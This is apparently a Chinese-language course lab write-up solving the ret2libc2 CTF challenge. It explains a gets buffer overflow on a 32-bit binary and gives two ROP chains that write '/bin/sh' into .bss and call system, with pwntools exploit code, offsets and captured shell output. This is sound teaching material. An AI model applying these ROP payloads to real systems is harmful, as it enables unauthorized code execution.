# ret2libc2

> 讲义《实验 2 讲解 2026》第 49～58 页。样本是 i386 动态链接程序。二进制里没有 `"/bin/sh"`，但保留了 `gets` 和 `system@plt`：第一次 `gets` 溢出，回到第二次 `gets`，把 `"/bin/sh"` 写进 `.bss`，再调用 `system(buf2)`。

## 1. 样本与防护

| 项目 | 记录 |
| --- | --- |
| 题目二进制 | [`ret2libc2`](ret2libc2)，9968 字节 |
| SHA-256 | `dbad0d8698945060f287b6ffc685c6bb9802a6da04064e22af94771fad08b238` |
| 类型 | ELF 32-bit LSB executable，Intel 80386，动态链接，带调试信息，未 strip |
| 来源 | 讲义第 49～58 页配套样本（CTF-wiki medium-rop 的 ret2libc2，源码名 `ret2libc.c`） |
| 环境 | WSL2 Ubuntu 22.04.5，glibc 2.35，pwntools 4.15.1，ASLR 开启 |

`checksec`：

| 项目 | 结果 |
| --- | --- |
| Arch | i386-32-little |
| RELRO | Partial RELRO |
| Stack | No canary found |
| NX | NX enabled |
| PIE | No PIE (0x8048000) |

- NX 开启：不能执行栈或 `.bss` 里的数据，只能复用已有函数和 gadget。
- No PIE：`gets@plt`、`system@plt`、`.bss` 地址都固定。
- 动态链接到 `/lib/i386-linux-gnu/libc.so.6`；payload 只用二进制内地址，不依赖 libc 基址。

## 2. 程序与漏洞

`main` 的关键指令：

```asm
80486b3: lea  eax,[esp+0x1c]      ; buf
80486ba: call 8048460 <gets@plt>  ; 无长度检查
80486c4: leave
80486c5: ret
```

`secure` 里有 `system("no_shell_QQ")`，但 `main` 不调用它；它的作用只是让二进制保留 `system@plt`。

```asm
804863a: mov  DWORD PTR [esp],0x8048763  ; "no_shell_QQ"
8048641: call 8048490 <system@plt>
```

搜索确认没有 `"/bin/sh"`：

```text
$ strings -a -t x ret2libc2 | grep -F '/bin/sh' || echo 'NO /bin/sh FOUND'
NO /bin/sh FOUND
```

## 3. 关键值

| 名称 | 地址 / 值 | 说明 |
| --- | --- | --- |
| `gets@plt` | `0x08048460` | 第二次读入 `"/bin/sh"` |
| `system@plt` | `0x08048490` | 执行命令 |
| `pop ebx; ret` | `0x0804843d` | `_init` 尾部，方案一用来弹掉 gets 的参数槽 |
| `buf2` | `0x0804a080` | `.bss` 内可写地址，未被 stdin/stdout 占用 |
| 偏移 | `0x70 = 112` | `main` 的 buf 到返回地址 |

`.bss` 范围是 `0x0804a040`～`0x0804a0e3`；`0x0804a040` 和 `0x0804a060` 是 stdin/stdout 的 COPY 槽，所以选 `0x0804a080`。它只需要读写权限，不需要执行权限。

偏移推导：`and esp,-16`、`add esp,-0x80` 后，`buf = esp+0x1c = ebp-0x6c`，返回地址在 `ebp+4`，距离 `0x6c+4 = 0x70`。`cyclic` 实测也是 112。

## 4. 两种覆盖方案

32 位 cdecl：`[esp]` 是返回地址，`[esp+4]` 是第一个参数。第一次 `gets` 读 payload，`main` 的 `leave; ret` 进入下面的链。

### 4.1 方案一：`gets` + `pop ebx; ret` + `system`

| 偏移 | 内容 |
| --- | --- |
| `0x70` | `gets@plt` |
| `0x74` | `pop ebx; ret` |
| `0x78` | `buf2`（gets 的参数） |
| `0x7c` | `system@plt` |
| `0x80` | `0xdeadbeef`（system 的占位返回地址） |
| `0x84` | `buf2`（system 的参数） |

第二次 `gets` 把 `"/bin/sh"` 写入 `buf2`；返回后 `pop ebx` 弹掉 gets 的参数槽，`ret` 进入 `system`，此时 `[esp+4]` 正好是 `buf2`。

### 4.2 方案二：`gets` 的返回地址直接是 `system`

| 偏移 | 内容 |
| --- | --- |
| `0x70` | `gets@plt` |
| `0x74` | `system@plt` |
| `0x78` | `buf2`（gets 的参数，同时是 system 的占位返回地址） |
| `0x7c` | `buf2`（system 的参数） |

`gets` 返回后直接进入 `system`；`[esp]` 和 `[esp+4]` 都是 `buf2`。这个方案不需要 `pop` gadget，payload 少 8 字节。

### 4.3 对比

- 方案一需要 gadget，`system` 入口 `esp % 16 = 12`，对齐正常。
- 方案二不需要 gadget，但 `system` 入口 `esp % 16 = 4`，且返回地址是 NX 的 `buf2`；本机 glibc 2.35 实测可用，换 libc 后若崩溃优先用方案一。
- 两种方案 shell 退出后都会 `SIGSEGV`，不影响已经拿到的 shell。

## 5. exploit

[`exploit.py`](exploit.py)（方案一）：

```python
payload = b'A' * 0x70
payload += p32(0x08048460) + p32(0x0804843d) + p32(0x0804a080)
payload += p32(0x08048490) + p32(0xdeadbeef) + p32(0x0804a080)
p.sendline(payload)
p.sendline(b'/bin/sh')
```

[`exploit2.py`](exploit2.py)（方案二）：

```python
payload = flat([b'A' * 112, 0x08048460, 0x08048490, 0x0804a080, 0x0804a080])
p.sendline(payload)
p.sendline(b'/bin/sh')
```

在题目目录运行 `python3 exploit.py` 或 `python3 exploit2.py`，出现 `$` 后敲 `id`、`pwd`、`whoami`。

## 6. 实测

### 6.1 偏移

```text
Program received signal SIGSEGV, Segmentation fault.
0x62616164 in ?? ()
EIP=0x62616164
pwn cyclic -l 0x62616164 -> 112
```

### 6.2 方案一的栈

```text
第二次 gets：EIP=0x8048460 ESP=0xffffd420 [esp]=0x804843d [esp+4]=0x804a080
system：     EIP=0x8048490 ESP=0xffffd42c [esp]=0xdeadbeef [esp+4]=0x804a080
0x804a080 <buf2>: "/bin/sh"
```

### 6.3 方案二的栈

```text
system：EIP=0x8048490 ESP=0xffffd424 [esp]=0x804a080 [esp+4]=0x804a080
0x804a080 <buf2>: "/bin/sh"
```

栈地址随 ASLR 每次不同，判断依据是 `[esp]`、`[esp+4]` 和 `buf2` 里的字符串，不是固定地址。

### 6.4 拿到 shell

```text
$ python3 exploit.py
[+] Starting local process './ret2libc2': pid ...
[*] Switching to interactive mode
$ id
uid=1000(jyl1st) gid=1000(jyl1st) groups=...
$ pwd
/mnt/e/.../labs/classroom/ret2libc2
$ whoami
jyl1st
$ exit
[*] Process './ret2libc2' stopped with exit code -11 (SIGSEGV)
```

`exploit2.py` 同样拿到 shell；退出后返回到 `0x0804a080`，也是 `SIGSEGV`。

## 7. 结论与局限

- 没有 `"/bin/sh"` 时，用 `gets` 自己往 `.bss` 写一份；写入位置只需读写权限，不需要可执行。
- ROP 里第一次跳到 `gets` 负责写字符串，第二次跳到 `system` 负责执行；`main` 自己的 `gets` 只负责制造溢出。`pop ebx; ret` 和“gets 直接返回 system”都是在调整栈，让参数落在 `[esp+4]`。
- 只用二进制内固定地址，不依赖 libc 基址；ASLR 开启也能利用。
- 偏移 `0x70` 和 `buf2 = 0x0804a080` 都按本机样本实测/核对，换样本不能照抄。
- 只在本机 WSL 验证，未对远程环境复现。

## 8. 截图

| 文件 | 内容 |
| --- | --- |
| [`screenshots/ret2libc2_01_checksec.png`](screenshots/ret2libc2_01_checksec.png) | `file`、`checksec`、`ldd`，以及 `strings` 确认没有 `"/bin/sh"` |
| [`screenshots/ret2libc2_02_offset_cyclic.png`](screenshots/ret2libc2_02_offset_cyclic.png) | `cyclic` 崩溃值 `0x62616164`，`pwn cyclic -l` 得 112 |
| [`screenshots/ret2libc2_03_system_stack.png`](screenshots/ret2libc2_03_system_stack.png) | `system@plt` 入口：`[esp]=0xdeadbeef`、`[esp+4]=0x804a080`、`x/s` 显示 `"/bin/sh"` |
| [`screenshots/ret2libc2_04_shell.png`](screenshots/ret2libc2_04_shell.png) | `python3 exploit.py` 后 `id`、`pwd`、`whoami` |
| [`screenshots/ret2libc2_05_shell_scheme2.png`](screenshots/ret2libc2_05_shell_scheme2.png) | `python3 exploit2.py` 后 `id`、`pwd`、`whoami` |

截图 03 的 `ESP=0xffffccac` 与正文 `0xffffd42c` 不是同一次运行，ASLR 下正常；看 `[esp]`、`[esp+4]` 和 `buf2` 内容即可。
